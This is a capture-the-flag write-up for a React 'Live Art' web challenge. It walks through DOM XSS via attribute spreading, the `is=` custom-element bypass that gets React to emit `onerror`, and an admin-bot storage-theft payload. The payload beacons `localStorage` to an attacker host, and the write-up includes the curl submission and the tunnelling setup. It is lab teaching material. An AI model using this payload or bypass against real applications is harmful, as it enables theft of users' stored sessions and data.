# The Gauntlet — liveart (React custom-element XSS → admin-bot storage theft)

**Category:** Web Exploitation / Client-side · **Technique:** DOM XSS through a
React attribute-spread, unlocked by the `is=` custom-element bypass, exfiltrating
cross-origin `localStorage` from an admin bot.
**Origin:** picoCTF "Live Art" lineage — CyLab Academy deploy
**Endpoint:** `http://chatelaine.cylabacademy.net` (per-instance port, e.g. `:48468`)
**Flag:** `academy{beam_me_up_reacty_9a1c5ed9}` (each deploy sets its own via
`/challenge/metadata.json`; the source default is a placeholder)
**Status:** **SOLVED** live against the admin bot.

## Files (from `bundle.tar`)

| file | role |
|------|------|
| `client/src/components/viewer/index.tsx` | the sink: spreads URL-hash params straight onto an `<img>` |
| `client/src/hooks/index.ts` | `useHashParams` — reads `location.hash` into the spread object |
| `client/src/components/drawing/index.tsx` | the route that renders `Viewer` (at `/drawing/:page`) |
| `server/src/index.ts` | `/fan-mail` — queues a URL for the admin bot; only checks `http(s):` |
| `server/src/page-worker.ts` | the Puppeteer admin bot; stores the flag and visits your URL |

## TL;DR

The flag is the admin bot's own `localStorage["username"]`, held on the
`http://localhost:4000` origin inside the bot's browser. Storage is per-origin, so
the code that reads it must **run on that origin**. The viewer route renders
hash params onto an element, which is an XSS sink — but React 17 refuses to emit an
`onerror` handler on a plain `<img>`. Passing `is=` flips React into
custom-element mode, so it emits the literal `onerror`; a broken `src` fires it;
the handler reads storage and beacons the flag out.

## The sink (`viewer/index.tsx`)

```jsx
const params = useHashParams();           // every key=val from location.hash
return (
  <div><h1>Viewing</h1>
    <img src={props.image} {...dimensions} {...params} />
  </div>
);
```

`{...params}` splats arbitrary attacker attributes onto the `<img>`. Reachable at
`/drawing/<anything>#key=val&...` (the `Drawing` route renders `Viewer`).

## The bypass — React 17 `isCustomComponent`

Spreading `onerror=...` onto a normal `<img>` does nothing: React treats `onError`
(camelCase) as a synthetic event and silently drops a lowercase string `onerror`
on a known HTML element. React decides whether to pass unknown attributes through
verbatim with:

```js
// react-dom
function isCustomComponent(tagName, props) {
  if (tagName.indexOf('-') === -1) return typeof props.is === 'string';
  ...
}
```

The tag is hardcoded `img` (no hyphen), **but** if `props.is` is a string, the
element is treated as a custom element and React emits *every* prop as a literal
attribute — `onerror` included. So the hash must carry `is=` too.

Rendered result (verified via CDP against the live app):

```html
<img src="zzz" width="384" height="384" is="1"
     onerror="new Image().src='https://HOST/flag?f='+encodeURIComponent(JSON.stringify(localStorage))">
```

`src=zzz` resolves to `/drawing/zzz` → the SPA catch-all returns `index.html`
(200, `text/html`) → the image fails to decode → **native `onerror` fires**.

## The admin bot (`page-worker.ts`)

```js
await page.goto("http://localhost:4000");
await page.evaluate(([bongoCat, flag]) => {
  localStorage.setItem("image", bongoCat);
  localStorage.setItem("username", JSON.stringify(flag));   // <-- the flag
}, [bongoCat, flag]);
await page.close();
const secondPage = await browser.newPage();
await Promise.race([ secondPage.goto(url), sleep(3000) ]);  // visits YOUR url
await sleep(3000);
```

Flag lives in `localStorage["username"]` on `http://localhost:4000`. The bot gives
your page roughly a 3 s + 3 s window.

## The intended route, and why I skipped it

The challenge's own hint pushes a two-hop delivery: host a page, set
`window.name` (the one window property that survives a cross-origin top-level
navigation), then `location =` to the `localhost:4000` injection, and run
`onerror=eval(name)` so the long exfil code rides across in `window.name`.

That works, but it is fragile here: the `/drawing` route **cold-boots React and
blocks on `https://0.peerjs.com/peerjs/id`** before the viewer settles, so the
page-hop + redirect kept losing the bot's ~6 s window — the `onerror` fired after
`browser.close()`. My first two bot submissions beaconed `s1`/`s2` (my page ran)
but never the flag.

`/fan-mail` only validates the protocol:

```js
const asUrl = new URL(url);
if (asUrl.protocol !== "http:" && asUrl.protocol !== "https:") return 500;
```

So you can submit `http://localhost:4000/...` **directly**. That drops the hop
entirely, inlines the exfil in `onerror`, and hands the bot its full window to
boot the React app. That is the path that worked.

## The exploit (one URL, submitted to `/fan-mail`)

```
http://localhost:4000/drawing/x#is=1&src=zzz&onerror=<url-encoded>
```

where the decoded `onerror` is:

```js
new Image().src='https://YOUR_HOST/flag?f=' + encodeURIComponent(JSON.stringify(localStorage))
```

Submit it:

```bash
curl -X POST http://chatelaine.cylabacademy.net:PORT/fan-mail \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://localhost:4000/drawing/x#is=1&src=zzz&onerror=...url-encoded..."}'
```

The bot navigates to its own `localhost:4000`, React renders the poisoned `<img>`,
`src=zzz` 404s into an HTML body, `onerror` fires on that origin, and the beacon
lands on your host:

```
GET /flag?f={"username":"\"academy{beam_me_up_reacty_9a1c5ed9}\"","allow-viewers":"false","image":"[[...]]"}
```

## Delivery notes (the part that actually cost time)

The exploit logic was right the first time; **getting a public host the bot could
reach was the fight**:

- `localhost.run` free tier returned `NXDOMAIN` for its own `*.app.lhr.life`
  (throttled). Dead end.
- `cloudflared` quick tunnel defaults to **QUIC/UDP 7844**, which the sandbox
  blocks (`failed to dial to edge with quic: timeout`). Fix:
  `cloudflared tunnel --url http://127.0.0.1:PORT --protocol http2` (TCP 443).
- macOS **negative-caches** `NXDOMAIN` for a fresh tunnel host for ~60 s, so local
  `curl` verification failed while `host`/the remote bot resolved fine. Verify with
  `curl --resolve host:443:IP` or just trust the bot's resolver.
- No CSP anywhere in the app, so the outbound `new Image()` beacon is unrestricted.

## Why `window.name` at all (the challenge's lesson)

The intended solve teaches that `window.name` persists across a cross-origin
top-level navigation — a real and useful primitive for carrying a payload past a
redirect. Here the direct-submission shortcut made it unnecessary, but the
technique is the keeper.

## Collected techniques

1. **React attribute-spread as an XSS sink** — `{...userControlled}` onto a DOM
   element.
2. **`is=` custom-element bypass** — forces React to emit otherwise-filtered
   attributes (`onerror`) verbatim.
3. **Admin-bot cross-origin storage theft** — self-origin JS beaconing
   `localStorage` out past a no-CSP app.
4. **`window.name` survives cross-origin navigation** (intended path; carried for
   future bot chains that genuinely need the hop).
